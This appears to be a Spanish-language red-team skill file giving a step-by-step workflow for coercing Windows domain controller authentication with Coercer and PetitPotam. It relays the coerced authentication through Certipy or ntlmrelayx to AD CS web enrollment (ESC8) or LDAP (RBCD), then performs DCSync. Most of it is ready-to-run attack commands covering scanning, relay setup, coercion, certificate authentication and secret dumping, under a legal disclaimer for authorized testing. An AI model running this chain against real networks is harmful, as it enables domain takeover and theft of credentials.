---`r`n---
name: coercing-authentication-with-coercer-petitpotam
description: Desencadenar la autenticación de cuenta de máquina con PetitPotam (MS-EFSR) y Coercer (MS-RPRN, MS-DFSNM, MS-FSRVP, MS-EVEN) mediante los modos scan/coerce/fuzz de Coercer, alimentando la autenticación NTLM forzada en un reenvío contra AD CS Web Enrollment (ESC8), LDAP (RBCD) o SMB. Utilizar en engaños autorizados para completar una cadena coercion-relay contra un Controlador de Dominio, o para validar detecciones de coerción y mitigaciones de firma/EPA.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- active-directory
- coercion
- petitpotam
- coercer
- ntlm-relay
- esc8
- forced-authentication
nist_csf:
- DE.CM-01
mitre_attack:
- T1187
---`r`n# Coercing Authentication with Coercer and PetitPotam

> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas y fines educativos únicamente. La coerción de autenticación combinada con reenvío NTLM puede conducir a la compromiso del dominio. Usar solo contra sistemas que usted posee o tiene autorización escrita explícita para probar. Uso no autorizado es ilegal.

## Overview

Muchas interfaces RPC de Windows exponen métodos que toman una ruta UNC y provocan que el servidor receptor autentique a esa ruta usando su **cuenta de máquina**. Un atacante que pueda acceder a estas interfaces puede forzar a un objetivo (comúnmente un Controlador de Dominio) a autenticarse en un host controlado por el atacante. Por sí solo esto es "Autenticación Forzada"; combinado con un **reenvío NTLM**, las credenciales de máquina coercidas se reenvían a un servicio que no enfoque firma/EPA, más famoso AD CS Web Enrollment (**ESC8**), obteniendo así un certificado para el Controlador de Dominio y finalmente compromiso del dominio.

**PetitPotam** (Gilles Lionel / topotam) abusa los métodos MS-EFSR (Encrypting File System Remote Protocol) `EfsRpcOpenFileRaw` / `EfsRpcEncryptFileSrv`. **Coercer** (p0dalirius) generaliza la técnica: es una herramienta en Python que automatiza la coerción de un servidor Windows para autenticarse a través de cualquier máquina mediante 12 métodos distribuidos entre múltiples protocolos — MS-EFSR (PetitPotam), MS-RPRN (PrinterBug/SpoolSample), MS-DFSNM (DFSCoerce), MS-FSRVP (ShadowCoerce), MS-EVEN, y más. Coercer opera en tres modos: **scan** (probar qué métodos RPC son accesibles/coercibles), **coerce** (desencadenar autenticación) y **fuzz** (investigar variaciones de rutas). Fuentes: [p0dalirius/Coercer](https://github.com/p0dalirius/Coercer), [topotam/PetitPotam](https://github.com/topotam/PetitPotam), [The Hacker Recipes â€” Forced Authentications](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications).

## When to Use

- Para completar una cadena ESC8/ESC11 forzando a un DC a autenticarse en un reenvío
- Para desencadenar autenticación de máquina para reenvío NTLM hacia LDAP (RBCD) o SMB
- Cuando se ha identificado un objetivo de reenvío pero no hay autenticación entrante natural
- Durante ingeniería de detección para generar telemetría de coerción para afinar al equipo azul
- Para validar que los DCs/servidores están parcheados y que las mitigaciones de reenvío (firma/EPA) funcionan

## Prerequisites

- Alcance autorizado incluyendo técnicas de coerción y reenvío NTLM
- Credenciales válidas (a menudo con privilegios bajos) del dominio; algunos métodos funcionan sin autenticación contra hosts no parcheados
- Un listener de reenvío (Certipy `relay` o Impacket `ntlmrelayx`) en un host accesible
- Alcance de red hacia los endpoints RPC del objetivo (135 + dinámicos, 445)
- Host de ataque Linux con Python 3.8+; instalar las herramientas:
  ```bash
  # Coercer
  pipx install coercer        # or: sudo python3 -m pip install coercer
  coercer --help
  # PetitPotam (source)
  git clone https://github.com/topotam/PetitPotam
  # Impacket (provides ntlmrelayx, dFSCoerce etc.)
  pipx install impacket
  ```

## Objectives

- Identificar qué métodos RPC de coerción expone el objetivo (modo scan)
- Establecer un reenvío NTLM apuntando a un servicio vulnerable (por ejemplo, AD CS web enrollment)
- Coercionar la cuenta de máquina del objetivo para autenticarse en el listener
- Obtener un artefacto reenviado (certificado DC mediante ESC8, escritura RBCD mediante LDAP)
- Documentar métodos coercibles y recomendar parches/mitigaciones

## MITRE ATT&CK Mapping

| ID | Technique | Application in this skill |
|----|-----------|---------------------------|
| T1187 | Forced Authentication | Usando los métodos RPC MS-EFSR/MS-RPRN/MS-DFSNM/MS-FSRVP para forzar a la cuenta de máquina del objetivo autenticarse en un host controlado por el atacante |

Técnicas encadenadas: T1557.001 (Poisonamiento LLMNR/NBT-NS y reenvío SMB/NTLM) y T1649 (Robar o forjar certificados de autenticación) cuando se reenvía a AD CS.

## Workflow

### Step 1: Scan the target for coercible methods
Usar el modo scan de Coercer para enumerar qué métodos RPC del objetivo pueden ser aprovechados. Esto identifica la mejor vector de coerción sin disparar un ataque completo.

```bash
coercer scan -u 'attacker' -p 'Passw0rd!' -d corp.local \
    -t 10.0.0.10 -l 10.0.0.50
```
`-t` es el objetivo (por ejemplo, el DC), `-l` es la IP del listener que debe recibir la autenticación forzada.

### Step 2: Stand up the relay (ESC8 example)
En una terminal separada, iniciar el reenvío apuntando al AD CS web enrollment para que cualquier autenticación reenviada del DC genere un certificado de DomainController.

```bash
# Certipy relay into HTTP web enrollment (ESC8)
certipy relay -target 'http://CA.CORP.LOCAL' -template 'DomainController'

# Alternative: Impacket ntlmrelayx
impacket-ntlmrelayx -t http://CA.CORP.LOCAL/certsrv/certfnsh.asp \
    -smb2support --adcs --template DomainController
```

### Step 3: Coerce authentication with Coercer
Desencadenar la cuenta de máquina del objetivo para autenticarse en el listener/reenvío. `--always-continue` intenta cada método hasta que uno tenga éxito.

```bash
coercer coerce -u 'attacker' -p 'Passw0rd!' -d corp.local \
    -t 10.0.0.10 -l 10.0.0.50 --always-continue
```
Para usar un método específico (más silencioso), filtrar por nombre del método:
```bash
coercer coerce -u 'attacker' -p 'Passw0rd!' -d corp.local \
    -t 10.0.0.10 -l 10.0.0.50 --filter-method-name PetitPotam
```

### Step 4: Coerce with PetitPotam directly (MS-EFSR)
PetitPotam es la coerción canónica de MS-EFSR y funciona sin autenticación contra DCs no parcheados. Sintaxis: `petitpotam.py <listener> <target>`.

```bash
# Unauthenticated attempt
python3 PetitPotam.py 10.0.0.50 10.0.0.10
# Authenticated (more reliable on patched-but-vulnerable hosts)
python3 PetitPotam.py -u attacker -p 'Passw0rd!' -d corp.local 10.0.0.50 10.0.0.10
```

### Step 5: Use the relayed result
Para ESC8, el reenvío escribe un certificado del DC (`dc.pfx`). Autenticarse como el DC y DCSync.

```bash
certipy auth -pfx 'dc$.pfx' -dc-ip 10.0.0.100
# Then DCSync with the recovered DC credential
impacket-secretsdump -k -no-pass 'corp.local/dc$@dc.corp.local' -just-dc
```

### Step 6: Relay to LDAP for RBCD (alternative chain)
Si ESC8 no está disponible, reenviar la autenticación coercida a LDAP para configurar Resource-Based Constrained Delegation.

```bash
# Relay to LDAP and delegate to attacker-controlled computer account
impacket-ntlmrelayx -t ldap://dc.corp.local --delegate-access \
    --escalate-user 'attacker$' -smb2support
# Then coerce as in Step 3
```

### Step 7: Fuzz mode for unpatched-path discovery (research)
Modo fuzz varía rutas UNC para encontrar caminos de coerción que bypassen parches parciales.

```bash
coercer fuzz -u 'attacker' -p 'Passw0rd!' -d corp.local \
    -t 10.0.0.10 -l 10.0.0.50
```

## Tools and Resources

| Resource | Purpose | Link |
|----------|---------|------|
| Coercer | Coerción automatizada multi-método (12 métodos) | https://github.com/p0dalirius/Coercer |
| PetitPotam | Coerción MS-EFSR | https://github.com/topotam/PetitPotam |
| Certipy relay | Target de reenvío ESC8/ESC11 | https://github.com/ly4k/Certipy |
| Impacket ntlmrelayx | Reenvío a AD CS / LDAP / SMB | https://github.com/fortra/impacket |
| The Hacker Recipes | Teoría de coerción y reenvío | https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications |

## Coercion Method Reference

| Method | Protocol | Notes |
|--------|----------|-------|
| PetitPotam | MS-EFSR | EfsRpcOpenFileRaw / EfsRpcEncryptFileSrv; clásico desencadenador ESC8 |
| PrinterBug / SpoolSample | MS-RPRN | RpcRemoteFindFirstPrinterChangeNotificationEx; necesita Spooler |
| DFSCoerce | MS-DFSNM | NetrDfsAddStdRoot; a menudo funciona tras parche de PetitPotam |
| ShadowCoerce | MS-FSRVP | IsPathSupported / IsPathShadowCopied |
| Others (Coercer) | MS-EVEN, etc. | 12 métodos en total; usar `scan` para enumerar |

## Validation Criteria

- [ ] El escaneo de Coercer identificó al menos un método de coerción accesible en el objetivo
- [ ] Se estableció un listener de reenvío contra un servicio confirmado vulnerable
- [ ] La cuenta de máquina del objetivo fue coercida para autenticarse en el listener
- [ ] Se obtuvo un artefacto reenviado (certificado DC, escritura RBCD o ejecución SMB)
- [ ] (ESC8) El certificado del DC se usó para autenticar y demostrar DCSync
- [ ] Los métodos coercibles fueron documentados con el host afectado y recomendación de parche
- [ ] Las mitigaciones de reenvío (firma/LDAP, EPA, filtros RPC) fueron validadas o señaladas